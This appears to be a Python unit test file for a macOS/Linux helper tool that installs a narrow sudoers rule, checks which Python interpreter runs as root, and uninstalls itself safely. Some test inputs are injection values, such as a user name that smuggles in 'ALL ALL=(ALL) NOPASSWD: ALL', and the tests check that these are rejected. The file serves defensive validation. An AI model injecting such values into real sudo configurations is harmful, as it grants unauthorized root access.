        link = os.path.join(self.base, "Python3.framework")
        os.symlink(real, link)
        done = self.prologue(link, owner=self.me)
        self.assertEqual(done.returncode, 1)
        self.assertEqual(done.stdout, b"")
        self.assertFalse(helper.root_python_framework_ok(link, owner=self.me, stop=self.base))

    @unittest.skipUnless(os.path.isdir("/Library/Developer/CommandLineTools/Library/Frameworks"
                                       "/Python3.framework"), "no Command Line Tools python")
    def test_this_macs_command_line_tools_python_qualifies(self):
        done = self.prologue()
        self.assertEqual(done.returncode, 0, done.stderr)
        python = self.chosen(done)[0]
        self.assertTrue(python.startswith(helper.ROOT_PYTHON_FRAMEWORK + "/"), python)
        self.assertTrue(helper.root_python_framework_ok())

    def test_the_rule_is_installed_only_where_that_python_qualifies(self):
        runner = mock.Mock(side_effect=AssertionError("ran"))
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper.platform, "system", return_value="Darwin"), \
                mock.patch.object(helper, "root_python_framework_ok", return_value=False), \
                mock.patch.object(helper, "visudo_path", return_value="/usr/sbin/visudo"), \
                mock.patch.object(helper, "SUDOERS_PATH", os.path.join(self.base, "swarmbar")), \
                mock.patch.object(helper, "run_command", runner):
            result = helper.install_sudoers({"user": "nobody"})
        self.assertFalse(result["ok"])
        self.assertIn("Command Line Tools", result["error"])
        runner.assert_not_called()
        with mock.patch.object(helper.platform, "system", return_value="Linux"), \
                mock.patch.object(helper, "root_python_framework_ok", return_value=False):
            self.assertTrue(helper.root_interpreter_ok())


class SudoersTests(unittest.TestCase):
    """The narrow sudo rule: one user, one command, checked by visudo."""

    def setUp(self):
        self.dir = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbs-"))
        self.addCleanup(shutil.rmtree, self.dir, True)
        self.path = os.path.join(self.dir, "swarmbar")
        for patch in (mock.patch.object(helper, "SUDOERS_PATH", self.path),
                      mock.patch.object(helper, "visudo_path", return_value="/usr/sbin/visudo"),
                      mock.patch.object(helper, "root_interpreter_ok", return_value=True)):
            patch.start()
            self.addCleanup(patch.stop)

    def test_sudoers_requires_root(self):
        runner = mock.Mock(side_effect=AssertionError("ran"))
        with mock.patch.object(os, "geteuid", return_value=1000), \
                mock.patch.object(helper, "run_command", runner):
            result = helper.install_sudoers({"user": "nobody"})
        self.assertFalse(result["ok"])
        self.assertEqual(os.listdir(self.dir), [])
        runner.assert_not_called()

    def test_sudoers_rejects_bad_user_names(self):
        runner = mock.Mock(side_effect=AssertionError("ran"))
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "run_command", runner):
            for bad in ("", "Root", "-x", "a b", "nobody\n", "x\nALL ALL=(ALL) NOPASSWD: ALL",
                        "../x", "a$b", "sbx-no-such-user", None, 0):
                result = helper.install_sudoers({"user": bad})
                self.assertFalse(result["ok"], bad)
        self.assertEqual(os.listdir(self.dir), [])
        runner.assert_not_called()

    def test_sudoers_installs_a_checked_rule(self):
        checked = {}

        def visudo(argv, timeout=5, input=None, **options):
            checked.setdefault("calls", []).append(list(argv))
            if argv[1] == "-cf":
                checked["argv"] = list(argv)
                with open(argv[-1]) as handle:
                    checked["text"] = handle.read()
                checked["mode"] = stat.S_IMODE(os.stat(argv[-1]).st_mode)
            return completed(argv, 0, "parsed OK\n")
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "run_command", visudo):
            result = helper.install_sudoers({"user": "nobody"})
        self.assertTrue(result["ok"], result)
        rule = "nobody ALL=(root) NOPASSWD: /usr/local/lib/swarmbar-helper\n"
        self.assertEqual(checked["argv"][:2], ["/usr/sbin/visudo", "-cf"])
        self.assertEqual(checked["text"], rule)
        self.assertEqual(checked["mode"], 0o440)
        # sudo's includedir skips names with a dot, so the unchecked file is
        # never live under a name sudo would read.
        self.assertIn(".", os.path.basename(checked["argv"][-1]))
        self.assertEqual(os.listdir(self.dir), ["swarmbar"])
        self.assertEqual(self.read(), rule)
        self.assertEqual(stat.S_IMODE(os.stat(self.path).st_mode), 0o440)
        # Then the whole configuration, with the rule in place.
        self.assertEqual(checked["calls"][-1], ["/usr/sbin/visudo", "-c"])

    def test_rule_that_breaks_the_whole_configuration_is_taken_out(self):
        def visudo(argv, timeout=5, input=None, **options):
            return completed(argv, 0 if argv[1] == "-cf" else 1, "")
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "run_command", visudo):
            result = helper.install_sudoers({"user": "nobody"})
        self.assertFalse(result["ok"])
        self.assertIn("removed", result["error"])
        self.assertEqual(os.listdir(self.dir), [])

    def test_narrow_rule_cannot_set_itself_up(self):
        installed = os.path.join(self.dir, "swarmbar-helper")
        shutil.copy(helper.__file__, installed)
        with mock.patch.object(helper, "__file__", installed), \
                mock.patch.object(helper, "HELPER_PATHS", (installed,)), \
                mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.dict(os.environ, {"SUDO_UID": "1000"}), \
                mock.patch.object(helper, "run_command", mock.Mock(side_effect=AssertionError)):
            self.assertTrue(helper.narrow_rule_run())
            self.assertIn("sudo rule", helper.install_sudoers({"user": "nobody"})["error"])
            self.assertIn("sudo rule", helper.install_helper({"dest": installed})["error"])
            out = io.StringIO()
            with mock.patch.object(sys, "stdout", out):
                code = helper.apply_main([apply_blob([{"op": "sudoers", "user": "nobody"}])])
            self.assertNotEqual(code, 0)
            self.assertIn("sudo rule", out.getvalue())
        self.assertFalse(os.path.lexists(self.path))
        # Root itself (sudo from root, or no sudo) is not the narrow rule,
        # and neither is a copy run from anywhere else.
        for env, path in (({"SUDO_UID": "0"}, installed), ({"SUDO_UID": ""}, installed),
                          ({"SUDO_UID": "1000"}, helper.__file__)):
            with mock.patch.object(helper, "__file__", path), \
                    mock.patch.object(helper, "HELPER_PATHS", (installed,)), \
                    mock.patch.object(os, "geteuid", return_value=0), \
                    mock.patch.dict(os.environ, env):
                self.assertFalse(helper.narrow_rule_run(), (env, path))

    def test_rule_visudo_rejects_is_never_installed(self):
        failing = lambda argv, timeout=5, input=None, **options: completed(argv, 1, "syntax error")
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "run_command", failing):
            result = helper.install_sudoers({"user": "nobody"})
        self.assertFalse(result["ok"])
        self.assertEqual(os.listdir(self.dir), [])

    def read(self):
        with open(self.path) as handle:
            return handle.read()


class UninstallTests(unittest.TestCase):
    """Removing a host: SwarmBar's own files go, and nothing goes while
    another Mac is watching."""

    def setUp(self):
        self.home = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbu-"))
        self.addCleanup(shutil.rmtree, self.home, True)
        self.dir = os.path.join(self.home, ".swarmbar")
        os.makedirs(self.dir, 0o700)
        self.installed = os.path.join(self.dir, "swarmbar-helper")
        for name in ("hook.lock", "hook.sock", "broker.sock", "swarmbar-helper"):
            open(os.path.join(self.dir, name), "w").close()
        self.sudoers = os.path.join(self.home, "sudoers-swarmbar")
        for patch in (mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home}),
                      mock.patch.object(helper, "helper_destination", return_value=self.installed),
                      mock.patch.object(helper, "SUDOERS_PATH", self.sudoers)):
            patch.start()
            self.addCleanup(patch.stop)

    def uninstall(self, others=0, relay=None):
        relay = relay if relay is not None else mock.Mock()
        with mock.patch.object(helper, "other_watchers", return_value=others):
            return helper.uninstall(relay), relay

    def test_relay_files_helper_and_directory_go(self):
        result, relay = self.uninstall()
        self.assertTrue(result["ok"], result)
        self.assertFalse(result["shared"])
        self.assertEqual(result["removed"], [self.installed, self.dir])
        self.assertEqual(result["kept"], [])
        self.assertFalse(os.path.lexists(self.dir))
        relay.close.assert_called_once()

    def test_a_bridge_script_undo_left_keeps_the_directory(self):
        script = os.path.join(self.dir, "swarmbar-remote-hook.sh")
        open(script, "w").close()
        result, _ = self.uninstall()
        self.assertTrue(result["ok"], result)
        self.assertEqual(sorted(os.listdir(self.dir)), ["swarmbar-remote-hook.sh"])
        self.assertEqual(result["kept"], [{"path": self.dir, "reason": "other files are still in it"}])

    def test_an_updated_home_is_clear_once_it_is_undone(self):
        # The copy an update left beside the script kept ~/.swarmbar there
        # for good, after Undo and Remove alike.
        scripts = [os.path.join(self.dir, name) for name in ("swarmbar-remote-hook.sh", "swarmbar-remote-kimi-hook.sh")]
        for script, left in zip(scripts, (True, False)):
            for path in [script] + ([script + ".backup-swarmbar"] if left else []):
                with open(path, "w") as handle:
                    handle.write("old\n")
            self.assertTrue(helper.write_file({"path": script, "content_b64": encoded("new\n"),
                                               "expect_sha256": sha("old\n"), "mode": 0o700})["ok"])
            self.assertTrue(helper.remove_file({"path": script})["removed"])
        result, _ = self.uninstall()
        self.assertEqual(result["kept"], [])
        self.assertFalse(os.path.lexists(self.dir))

    def test_another_mac_watching_changes_nothing(self):
        before = sorted(os.listdir(self.dir))
        result, relay = self.uninstall(others=1)
        self.assertEqual(result, {"ok": True, "shared": True, "removed": [], "kept": []})
        self.assertEqual(sorted(os.listdir(self.dir)), before)
        relay.close.assert_not_called()

    def test_an_unreadable_process_table_changes_nothing(self):
        before = sorted(os.listdir(self.dir))
        result, relay = self.uninstall(others=None)
        self.assertFalse(result["ok"])
        self.assertEqual(sorted(os.listdir(self.dir)), before)
        relay.close.assert_not_called()

    def test_a_link_in_place_of_the_directory_is_not_followed(self):
        shutil.rmtree(self.dir)
        target = os.path.join(self.home, "elsewhere")
        os.makedirs(target)
        open(os.path.join(target, "hook.lock"), "w").close()
        os.symlink(target, self.dir)
        result, _ = self.uninstall()
        self.assertEqual([k["path"] for k in result["kept"]], [self.dir])
        self.assertTrue(os.path.exists(os.path.join(target, "hook.lock")))

    def test_the_relay_stays_closed(self):
        open(os.path.join(self.dir, "swarmbar-remote-hook.sh"), "w").close()
        for name in ("hook.lock", "hook.sock", "broker.sock"):
            os.unlink(os.path.join(self.dir, name))
        relay = helper.HookRelay(emit=lambda message: None)
        self.addCleanup(relay.close)
        relay.refresh()
        self.assertTrue(os.path.exists(os.path.join(self.dir, "hook.sock")))
        result, _ = self.uninstall(relay=relay)
        self.assertTrue(result["ok"], result)
        self.assertFalse(os.path.lexists(os.path.join(self.dir, "hook.sock")))
        # A snapshot after the cleanup must not bind the sockets again.
        relay.refresh()
        self.assertEqual(sorted(os.listdir(self.dir)), ["swarmbar-remote-hook.sh"])

    def test_only_python_running_an_installed_helper_counts(self):
        me = os.getpid()
        framework = ("/Library/Developer/CommandLineTools/Library/Frameworks/Python3.framework/"
                     "Versions/3.9/Resources/Python.app/Contents/MacOS/Python")
        table = "".join("%d 1 %d someone ? %s %s\n" % row for row in [
            (me, 0, "python3", "python3 -I /usr/local/lib/swarmbar-helper"),
            (4001, 0, "sudo", "sudo -n /usr/local/lib/swarmbar-helper"),
            (4002, 0, "python3", "python3 -I /usr/local/lib/swarmbar-helper"),
            (4003, 1000, "python3.12", "/usr/bin/python3.12 -I /home/u/.swarmbar/swarmbar-helper"),
            (4004, 0, "python3", "python3 -I /usr/local/lib/swarmbar-helper probe"),
            (4005, 0, "python3", "python3 /usr/local/lib/swarmbar-helper apply eJx"),
            (4006, 1000, "vim", "vim /usr/local/lib/swarmbar-helper"),
            (4007, 0, "python3", "python3 -I - probe"),
            # How macOS lists a framework python, the shebang run included.
            (4008, 0, "Python", framework + " -I /usr/local/lib/swarmbar-helper")])
        failing = lambda argv, timeout=5, input=None, **options: completed(argv, 1, "")
        for system, patched in on_each_system(FakeTable(table)):
            runner = FakeRunner(ps=table)
            with self.subTest(system=system), patched, mock.patch.object(helper, "_WATCH_LOCK", None):
                with mock.patch.object(helper, "run_command", runner):
                    self.assertEqual(helper.processes_running_a_helper(), 3)
                    self.assertEqual(helper.other_watchers(), 3)
                # Only a python's arguments are ever asked for.
                asked = ",".join(call[call.index("-p") + 1] for call in runner.calls if "-p" in call)
                self.assertFalse({"4001", "4006"} & set(asked.split(",")), asked)
                with mock.patch.object(helper, "run_command", failing):
                    self.assertIsNone(helper.other_watchers())

    def test_a_root_helper_that_goes_by_its_own_name_counts(self):
        # The first line of the root helper from 0.1.15 to 0.1.18 names
        # python itself. Linux then calls the process after the file, in the
        # 15 bytes it keeps, and an older SwarmBar on another Mac still runs
        # one: removed from under it, that Mac loses the host.
        table = ("4002 1 0 root ? swarmbar-helper /usr/bin/python3 -I /usr/local/lib/swarmbar-helper\n"
                 # Not one that serves: the sh of a newer helper on its way to
                 # python, an editor, and the probe.
                 "4003 1 0 root ? swarmbar-helper /bin/sh /usr/local/lib/swarmbar-helper\n"
                 "4004 1 0 root ? swarmbar-helper vim /usr/local/lib/swarmbar-helper\n"
                 "4005 1 0 root ? swarmbar-helper /usr/bin/python3 -I /usr/local/lib/swarmbar-helper probe\n")
        for system, patched in on_each_system(FakeTable(table)):
            with self.subTest(system=system), patched, \
                    mock.patch.object(helper, "run_command", FakeRunner(ps=table)):
                self.assertEqual(helper.processes_running_a_helper(), 1)

    def test_a_programs_file_name_cannot_hide_a_helper(self):
        # A name with a line break in it can say anything of any pid.
        table = ("4002 1 0 root ? Python /x/Python.app/Contents/MacOS/Python -I /usr/local/lib/swarmbar-helper\n"
                 "4003 1 7777 v ? tool ./tool\n4004 1 7777 v ? tool ./tool\n")
        facts = {4003: {"ucomm": "\n4002 vim"}, 4004: {"ucomm": "\n4004 Python"}}
        with mock.patch.object(helper, "run_command", FakeRunner(ps=table, facts=facts)), on_darwin():
            self.assertEqual(helper.processes_running_a_helper(), 1)

    def test_names_that_cannot_be_read_are_not_taken_for_none(self):
        table = "4002 1 0 root ? Python Python -I /usr/local/lib/swarmbar-helper\n"

        class NoNames(FakeRunner):
            def __call__(self, argv, timeout=5, **options):
                if "ucomm=" in argv[-1]:
                    raise subprocess.TimeoutExpired(argv, timeout)
                return FakeRunner.__call__(self, argv, timeout, **options)
        with mock.patch.object(helper, "run_command", NoNames(ps=table)), on_darwin():
            self.assertIsNone(helper.processes_running_a_helper())

    def test_a_user_who_could_not_be_looked_at_is_not_taken_for_nobody(self):
        # Root's helper, or one of a home here, may be among what was not
        # seen. A user with no home here runs no installed copy, and cannot
        # stop a host being removed by running many pythons.
        table = "4002 1 0 root ? python3 python3 -I x\n4003 1 7777 v ? python3 python3 -I x\n"
        real = helper.arguments
        for unread, expected in ((0, None), (7777, 0)):
            with mock.patch.object(helper, "run_command", FakeRunner(ps=table)), on_darwin(), \
                    mock.patch.object(helper, "arguments", lambda uid, pids, seconds: None
                                      if uid == unread else real(uid, pids, seconds)):
                self.assertEqual(helper.processes_running_a_helper(), expected)
        with mock.patch.object(helper, "run_command", FakeRunner(ps=table * 3)), on_darwin(), \
                mock.patch.object(helper, "MAX_ROWS_PER_USER", 2):
            self.assertIsNone(helper.processes_running_a_helper())

    def test_another_helpers_lock_counts_whatever_ps_says(self):
        path = os.path.join(self.home, "installed")
        open(path, "w").close()
        mine = os.open(path, os.O_RDONLY)
        theirs = os.open(path, os.O_RDONLY)
        self.addCleanup(os.close, mine)
        self.addCleanup(os.close, theirs)
        helper.fcntl.flock(mine, helper.fcntl.LOCK_SH)
        helper.fcntl.flock(theirs, helper.fcntl.LOCK_SH)
        self.assertTrue(helper.lock_held_elsewhere(mine))
        empty = lambda argv, timeout=5, input=None, **options: completed(argv, 0, "")
        with mock.patch.object(helper, "run_command", empty), \
                mock.patch.object(helper, "_WATCH_LOCK", mine):
            self.assertEqual(helper.other_watchers(), 1)
            helper.fcntl.flock(theirs, helper.fcntl.LOCK_UN)
            self.assertEqual(helper.other_watchers(), 0)
        # Left holding it shared, as a serving helper should be.
        with self.assertRaises(OSError):
            helper.fcntl.flock(theirs, helper.fcntl.LOCK_EX | helper.fcntl.LOCK_NB)

    def test_a_sudo_run_clears_every_home(self):
        # Full passwordless sudo looks like the narrow rule from inside
        # (a login user, through sudo, running the installed copy), so a
        # sudo run must not narrow the cleanup to that user's home. The
        # helper copy here is this test user's, which faked root rightly
        # refuses, so it is taken out of the way first.
        os.unlink(self.installed)
        real_euid = os.geteuid()

        def as_owner(owner, kind, directory):
            # The step child runs as the home's owner, not as root.
            with mock.patch.object(os, "geteuid", return_value=real_euid):
                return helper.STEP_BY_KIND[kind](directory, None)
        with mock.patch.object(helper, "narrow_rule_run", return_value=True), \
                mock.patch.dict(os.environ, {"SUDO_UID": str(os.getuid() + 1)}), \
                mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "run_as_user", side_effect=as_owner):
            result, _ = self.uninstall()
        self.assertTrue(result["ok"], result)
        self.assertIn(self.dir, result["removed"])
        self.assertFalse(os.path.lexists(self.dir))

    def test_only_swarmbars_exact_rule_matches(self):
        rule = helper.SUDOERS_RULE.fullmatch
        self.assertTrue(rule("nobody ALL=(root) NOPASSWD: /usr/local/lib/swarmbar-helper\n"))
        for other in ("nobody ALL=(root) NOPASSWD: /usr/local/lib/swarmbar-helper",
                      "nobody ALL=(root) NOPASSWD: /usr/local/lib/swarmbar-helper\nALL ALL=(ALL) ALL\n",
                      "ALL ALL=(ALL) NOPASSWD: ALL\n",
                      "nobody ALL=(root) NOPASSWD: /usr/local/lib/swarmbar-helperX\n"):
            self.assertIsNone(rule(other), other)

    def write_rule(self, text):
        with open(self.sudoers, "w") as handle:
            handle.write(text)

    def as_root_owned(self):
        real = os.fstat
        def fstat(fd):
            info = real(fd)
            return os.stat_result((info.st_mode, info.st_ino, info.st_dev, info.st_nlink, 0,
                                   info.st_gid, info.st_size, int(info.st_atime),
                                   int(info.st_mtime), int(info.st_ctime)))
        return mock.patch.object(helper.os, "fstat", fstat)

    def test_swarmbars_rule_is_removed_as_root(self):
        self.write_rule("nobody ALL=(root) NOPASSWD: /usr/local/lib/swarmbar-helper\n")
        with mock.patch.object(os, "geteuid", return_value=0), self.as_root_owned(), \
                mock.patch.dict(os.environ, {"SUDO_USER": "nobody"}):
            self.assertEqual(helper.remove_sudoers_rule(), (self.sudoers, None))
        self.assertFalse(os.path.lexists(self.sudoers))

    def test_another_users_rule_is_kept(self):
        # Their Mac may be asleep, and it cannot put the rule back itself.
        self.write_rule("nobody ALL=(root) NOPASSWD: /usr/local/lib/swarmbar-helper\n")
        for user in ("zach", None):
            env = {key: value for key, value in os.environ.items() if key != "SUDO_USER"}
            if user:
                env["SUDO_USER"] = user
            with mock.patch.object(os, "geteuid", return_value=0), self.as_root_owned(), \
                    mock.patch.dict(os.environ, env, clear=True):
                self.assertEqual(helper.remove_sudoers_rule(), (None, "it lets nobody run the helper"))
        self.assertTrue(os.path.exists(self.sudoers))

    def test_any_other_rule_is_kept(self):
        self.write_rule("nobody ALL=(ALL) NOPASSWD: ALL\n")
        with mock.patch.object(os, "geteuid", return_value=0), self.as_root_owned():
            self.assertEqual(helper.remove_sudoers_rule(), (None, "not the rule SwarmBar writes"))
        # A file root does not own is not one install_sudoers wrote.
        self.write_rule("nobody ALL=(root) NOPASSWD: /usr/local/lib/swarmbar-helper\n")
        with mock.patch.object(os, "geteuid", return_value=0):
            self.assertEqual(helper.remove_sudoers_rule(), (None, "not the rule SwarmBar writes"))
        self.assertTrue(os.path.exists(self.sudoers))
        # Not root: nothing to look at.
        self.assertEqual(helper.remove_sudoers_rule(), (None, None))


if __name__ == "__main__":
    unittest.main(verbosity=2)
